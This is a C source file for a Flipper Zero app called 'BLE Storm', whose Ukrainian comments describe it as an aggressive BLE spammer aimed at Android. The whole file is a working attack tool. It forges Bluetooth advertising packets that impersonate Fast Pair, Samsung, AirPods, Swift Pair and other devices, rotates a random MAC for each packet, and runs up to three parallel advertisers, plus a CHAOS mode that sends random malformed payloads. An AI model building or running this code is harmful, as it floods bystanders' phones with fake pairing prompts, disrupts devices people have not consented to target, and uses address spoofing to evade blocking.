/**
 * BLE Storm — максимально злий BLE-спемер для Android (і не тільки).
 * До 3 паралельних adv-set, свій MAC і свій payload на кожен пакет,
 * 4 профілі щільності, режим CHAOS, вотчдог на BLE-стек.
 *
 * Збірка: applications_user/ble_storm/ -> fbt fap_ble_storm
 */

#include <string.h>
#include <furi.h>
#include <furi_hal.h>
#include <gui/gui.h>
#include <input/input.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <ble/ble.h>

#define TAG "BleStorm"

#define MAX_SETS    3
#define PAYLOAD_MAX 31
#define LABEL_LEN   20

typedef struct {
    uint8_t handle;
    uint8_t mode;
    bool created;
    bool running;
    uint8_t buf[PAYLOAD_MAX];
    uint8_t len;
} Advertiser;

typedef struct {
    const char* name;
    uint16_t interval_ms;
    uint8_t sets;
    bool chaos;
} Profile;

static const Profile profiles[] = {
    {"SOFT",  40, 1, false},
    {"HARD",  22, 2, false},
    {"STORM", 12, 3, false},
    {"CHAOS", 10, 3, true},
};
#define PROFILE_COUNT (sizeof(profiles) / sizeof(profiles[0]))

typedef struct {
    FuriTimer* timer;
    Gui* gui;
    ViewPort* view_port;
    NotificationApp* notifications;

    Advertiser adv[MAX_SETS];
    uint8_t profile;
    bool running;
    uint32_t sent;
    uint32_t last_sent;
    uint32_t last_rate;
    uint32_t pps;
    uint32_t errors;
    uint32_t ticks;
    char label[LABEL_LEN];
} BleStormApp;

/* ================= payload-арсенал ================= */

static const uint32_t fastpair_ids[] = {
    0x0001E7, 0x0001E8, 0x0001E9, 0x0001EA, 0x0001EB, 0x0001EC, 0x0001ED,
    0x0001EE, 0x0001EF, 0x0000F0, 0x0000F1, 0x0000F2, 0x0000F3, 0x0000E5,
    0x0000E6, 0x0000D0, 0x0000C1, 0x0000B7, 0x0000A3, 0x00009F, 0x00008B,
};
#define FASTPAIR_COUNT (sizeof(fastpair_ids) / sizeof(fastpair_ids[0]))

static uint8_t b_flags(uint8_t* o) {
    o[0] = 0x02; o[1] = 0x01; o[2] = 0x06;
    return 3;
}

static uint8_t b_name(uint8_t* o, uint8_t i, const char* n) {
    uint8_t l = (uint8_t)strlen(n);
    o[i++] = l + 1;
    o[i++] = 0x09;
    memcpy(&o[i], n, l);
    return i + l;
}

static uint8_t b_mfr(uint8_t* o, uint8_t i, uint16_t cid, const uint8_t* d, uint8_t n) {
    o[i++] = n + 3;
    o[i++] = 0xFF;
    o[i++] = (uint8_t)(cid & 0xFF);
    o[i++] = (uint8_t)(cid >> 8);
    memcpy(&o[i], d, n);
    return i + n;
}

static uint8_t b_fastpair(uint8_t* o) {
    uint32_t id = fastpair_ids[furi_hal_random_get() % FASTPAIR_COUNT];
    uint8_t i = b_flags(o);
    o[i++] = 0x07; o[i++] = 0x16; o[i++] = 0x2C; o[i++] = 0xFE;
    o[i++] = id & 0xFF;
    o[i++] = (id >> 8) & 0xFF;
    o[i++] = (id >> 16) & 0xFF;
    o[i++] = 0x00;
    return i;
}

static uint8_t b_samsung_buds(uint8_t* o) {
    static const uint8_t d[] = {0x01,0x00,0x02,0x00,0x01,0x01,0xFF,0x00,0x00,0x43};
    return b_name(o, b_mfr(o, b_flags(o), 0x0075, d, sizeof(d)), "Galaxy Buds");
}

static uint8_t b_samsung_watch(uint8_t* o) {
    static const uint8_t d[] = {0x01,0x00,0x02,0x00,0x01,0x03,0xFF,0x00,0x00,0x43};
    return b_name(o, b_mfr(o, b_flags(o), 0x0075, d, sizeof(d)), "Galaxy Watch");
}

static uint8_t b_smarttag(uint8_t* o) {
    static const uint8_t d[] = {0x01,0x00,0x02,0x00,0x01,0x01,0xFF,0x00,0x00,0x43};
    return b_name(o, b_mfr(o, b_flags(o), 0x0075, d, sizeof(d)), "SmartTag2");
}

static uint8_t b_sony(uint8_t* o) {
    return b_name(o, b_fastpair(o), "WH-1000XM4");
}

static uint8_t b_pixel(uint8_t* o) {
    return b_name(o, b_fastpair(o), "Pixel Buds Pro");
}

static uint8_t b_bose(uint8_t* o) {
    static const uint8_t d[] = {0x01, 0x00};
    return b_name(o, b_mfr(o, b_flags(o), 0x009E, d, sizeof(d)), "Bose QC45");
}

static uint8_t b_jbl(uint8_t* o) {
    static const uint8_t d[] = {0x01, 0x00};
    return b_name(o, b_mfr(o, b_flags(o), 0x0054, d, sizeof(d)), "JBL Tune");
}

static uint8_t b_xiaomi(uint8_t* o) {
    static const uint8_t d[] = {0x01, 0x00};
    return b_name(o, b_mfr(o, b_flags(o), 0x0157, d, sizeof(d)), "Mi Buds 5");
}

static uint8_t b_huawei(uint8_t* o) {
    static const uint8_t d[] = {0x01, 0x00};
    return b_name(o, b_mfr(o, b_flags(o), 0x01E0, d, sizeof(d)), "FreeBuds 5");
}

static uint8_t b_tile(uint8_t* o) {
    static const uint8_t d[] = {0x02, 0x01, 0x00};
    return b_name(o, b_mfr(o, b_flags(o), 0x0084, d, sizeof(d)), "Tile");
}

static uint8_t b_swiftpair(uint8_t* o) {
    static const uint8_t d[] = {0x03, 0x00, 0x80};
    return b_name(o, b_mfr(o, b_flags(o), 0x0006, d, sizeof(d)), "Swift Pair");
}

static uint8_t b_airpods(uint8_t* o) {
    uint8_t i = b_flags(o);
    o[i++] = 0x10; o[i++] = 0xFF; o[i++] = 0x4C; o[i++] = 0x00;
    o[i++] = 0x07; o[i++] = 0x19; o[i++] = 0x07; o[i++] = 0x02;
    o[i++] = 0x20; o[i++] = 0x02; o[i++] = 0x1E; o[i++] = 0xFF;
    for (int k = 0; k < 2; k++) o[i++] = furi_hal_random_get() & 0xFF;
    o[i++] = 0x00; o[i++] = 0x00;
    return b_name(o, i, "AirPods");
}

static uint8_t b_chaos(uint8_t* o) {
    uint8_t i = b_flags(o);
    uint8_t n = 4 + (furi_hal_random_get() % 12);
    o[i++] = n + 3;
    o[i++] = 0x16;
    o[i++] = furi_hal_random_get() & 0xFF;
    o[i++] = furi_hal_random_get() & 0xFF;
    for (uint8_t k = 0; k < n; k++) o[i++] = furi_hal_random_get() & 0xFF;
    if (i < 22) {
        uint8_t nl = 1 + (furi_hal_random_get() % (28 - i));
        if (nl > 12) nl = 12;
        o[i++] = nl + 1;
        o[i++] = 0x09;
        for (uint8_t k = 0; k < nl; k++) o[i++] = (uint8_t)('A' + (furi_hal_random_get() % 26));
    }
    return i;
}

typedef uint8_t (*Builder)(uint8_t* out);

static const Builder builders[] = {
    b_fastpair, b_fastpair, b_samsung_buds, b_samsung_watch, b_sony, b_pixel,
    b_bose, b_jbl, b_xiaomi, b_huawei, b_tile, b_smarttag, b_swiftpair, b_airpods,
};
static const char* const builder_names[] = {
    "Fast Pair", "Fast Pair", "Samsung Buds", "Samsung Watch", "Sony", "Pixel Buds",
    "Bose", "JBL", "Xiaomi", "Huawei", "Tile", "SmartTag", "Swift Pair", "AirPods",
};
#define BUILDER_COUNT (sizeof(builders) / sizeof(builders[0]))

/* ================= постріл ================= */

static void fire(BleStormApp* app, uint8_t set) {
    Advertiser* a = &app->adv[set];
    if (!a->created) return;

    uint8_t kind;
    if (profiles[app->profile].chaos && (furi_hal_random_get() % 3) == 0) {
        kind = 0xFF;
    } else {
        kind = (furi_hal_random_get() + set) % BUILDER_COUNT;
    }

    if (kind == 0xFF) {
        a->len = b_chaos(a->buf);
        strlcpy(app->label, "CHAOS", LABEL_LEN);
    } else {
        a->len = builders[kind](a->buf);
        strlcpy(app->label, builder_names[kind], LABEL_LEN);
    }
    if (a->len > PAYLOAD_MAX) a->len = PAYLOAD_MAX;

    uint8_t mac[6];
    for (int i = 0; i < 6; i++) mac[i] = furi_hal_random_get() & 0xFF;
    mac[0] = (mac[0] & 0x3F) | 0xC0; /* static random address */

    if (a->running) {
        gap_advertiser_stop(a->handle);
        a->running = false;
    }
    if (hci_le_set_advertising_set_random_address(a->handle, mac) != 0) {
        hci_le_set_random_address(mac); /* фолбек для старих SDK */
        app->errors++;
    }
    if (gap_advertiser_update_adv_data(a->handle, a->buf, a->len) != 0) app->errors++;
    if (gap_advertiser_start(a->handle, a->mode) == 0) {
        a->running = true;
        app->sent++;
    } else {
        app->errors++;
    }
}

static void tick(void* ctx) {
    BleStormApp* app = ctx;
    if (!app->running) return;

    if (!furi_hal_bt_is_radio_stack_ready()) {
        furi_hal_bt_start_radio_stack();
        app->errors++;
    }

    furi_hal_bt_lock_core2();
    for (uint8_t s = 0; s < profiles[app->profile].sets; s++) fire(app, s);
    furi_hal_bt_unlock_core2();

    app->ticks++;
    if ((app->ticks & 0x07) == 0) {
        notification_message(app->notifications, &sequence_blink_blue_10);
    }

    uint32_t now = furi_get_tick();
    if (now - app->last_rate >= furi_ms_to_ticks(1000)) {
        uint32_t dt = furi_ticks_to_ms(now - app->last_rate);
        app->pps = dt ? (app->sent - app->last_sent) * 1000 / dt : 0;
        app->last_sent = app->sent;
        app->last_rate = now;
    }

    if ((app->ticks & 0x03) == 0) view_port_update(app->view_port);
}

/* ================= GUI ================= */

static void draw_callback(Canvas* canvas, void* ctx) {
    BleStormApp* app = ctx;
    canvas_clear(canvas);
    canvas_set_font(canvas, FontPrimary);
    canvas_draw_str(canvas, 2, 12, "BLE STORM");

    canvas_set_font(canvas, FontSecondary);
    char line[40];
    snprintf(line, sizeof(line), "%lu pkt/s  |  %s", (unsigned long)app->pps,
             profiles[app->profile].name);
    canvas_draw_str(canvas, 2, 25, line);
    snprintf(line, sizeof(line), "sent %lu  err %lu", (unsigned long)app->sent,
             (unsigned long)app->errors);
    canvas_draw_str(canvas, 2, 36, line);
    canvas_draw_str(canvas, 2, 47, app->label);

    if (app->running) {
        canvas_draw_str(canvas, 2, 62, "<> prof  OK stop  Back");
    } else {
        canvas_draw_str(canvas, 2, 62, "<> prof  OK START  Back");
    }
}

/* ================= життєвий цикл adv ================= */

static void adv_down(BleStormApp* app) {
    furi_timer_stop(app->timer);
    furi_hal_bt_lock_core2();
    for (uint8_t s = 0; s < MAX_SETS; s++) {
        Advertiser* a = &app->adv[s];
        if (a->running) gap_advertiser_stop(a->handle);
        a->running = false;
        if (a->created) gap_advertiser_delete(a->handle);
        a->created = false;
    }
    furi_hal_bt_unlock_core2();
}

static bool adv_up(BleStormApp* app) {
    static const uint8_t modes[MAX_SETS] = {
        GAP_ADV_MODE_LOW_DUTY_CYCLE_CONNECTABLE,
        GAP_ADV_MODE_NON_CONNECTABLE,
        GAP_ADV_MODE_SCANNABLE_UNDIRECTED,
    };

    GapAdv_params_t params = {
        .conn_mode = GAP_ADV_CONN_MODE_UNDIRECTED,
        .disc_mode = GAP_ADV_DISC_MODE_GEN_DISC,
        .min_conn_interval = 0x0006,
        .max_conn_interval = 0x0008,
        .slave_latency = 0,
        .supervision_timeout = 0x0C80,
        .min_ce_len = 0,
        .max_ce_len = 0,
    };

    furi_hal_bt_lock_core2();
    uint8_t created = 0;
    for (uint8_t s = 0; s < profiles[app->profile].sets && s < MAX_SETS; s++) {
        Advertiser* a = &app->adv[s];
        a->mode = modes[s];
        if (gap_advertiser_create(&a->handle, &params) == 0) {
            a->created = true;
            created++;
        }
    }
    furi_hal_bt_unlock_core2();

    if (!created) {
        app->errors++;
        return false;
    }

    app->sent = app->last_sent = 0;
    app->pps = 0;
    app->last_rate = furi_get_tick();
    app->running = true;
    furi_timer_start(app->timer, furi_ms_to_ticks(profiles[app->profile].interval_ms));
    return true;
}

static void toggle(BleStormApp* app) {
    if (app->running) {
        app->running = false;
        adv_down(app);
        notification_message(app->notifications, &sequence_double_vibro);
    } else {
        furi_hal_bt_start_radio_stack();
        if (adv_up(app)) {
            notification_message(app->notifications, &sequence_single_vibro);
        }
    }
    view_port_update(app->view_port);
}

static void input_callback(InputEvent* event, void* ctx) {
    BleStormApp* app = ctx;
    if (event->type != InputTypeShort && event->type != InputTypeRepeat) return;

    if (event->key == InputKeyOk && event->type == InputTypeShort) {
        toggle(app);
    } else if (event->key == InputKeyLeft || event->key == InputKeyRight) {
        if (event->key == InputKeyRight) {
            app->profile = (app->profile + 1) % PROFILE_COUNT;
        } else {
            app->profile = (app->profile + PROFILE_COUNT - 1) % PROFILE_COUNT;
        }
        if (app->running) {
            app->running = false;
            adv_down(app);
            adv_up(app);
        }
        notification_message(app->notifications, &sequence_single_vibro);
        view_port_update(app->view_port);
    } else if (event->key == InputKeyBack) {
        view_port_enabled_set(app->view_port, false);
    }
}

int32_t ble_storm_app(void* p) {
    UNUSED(p);

    BleStormApp* app = malloc(sizeof(BleStormApp));
    memset(app, 0, sizeof(BleStormApp));
    app->profile = 2; /* STORM за замовчуванням */
    strlcpy(app->label, "idle", LABEL_LEN);

    app->notifications = furi_record_open(RECORD_NOTIFICATION);
    app->gui = furi_record_open(RECORD_GUI);
    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    app->timer = furi_timer_alloc(tick, FuriTimerTypePeriodic, app);
    app->last_rate = furi_get_tick();

    furi_hal_bt_start_radio_stack();
    adv_up(app);

    while (view_port_is_enabled(app->view_port)) {
        furi_delay_ms(50);
    }

    adv_down(app);
    furi_timer_free(app->timer);
    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);
    free(app);
    return 0;
}